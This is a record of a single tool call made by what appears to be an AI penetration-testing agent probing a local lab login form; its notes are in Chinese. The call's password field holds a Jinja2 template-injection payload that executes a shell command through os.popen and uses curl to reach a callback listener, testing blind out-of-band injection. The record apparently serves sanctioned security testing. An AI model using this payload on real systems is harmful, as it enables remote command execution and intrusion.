# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试password参数OOB盲注通道完成三通道验证

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 发送OOB探针后检查本地HTTP回调日志确认带外通道","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32789/login\", \"method\": \"POST\", \"post-params\": \"username=test\u0026password={{config.__class__.__init__.__globals__['os'].popen('curl http://127.0.0.1:9999/oob_pwd').read()}}\", \"timeout\": 10, \"show-request\": \"yes\", \"redirect-times\": 3, \"https\": \"auto\"}","human_readable_thought":"测试password参数OOB盲注通道完成三通道验证","identifier":"test_password_oob_blind","next_movements":[{"id":"test_boolean_blind","op":"done"},{"id":"test_oob_blind","op":"done"}]}
```

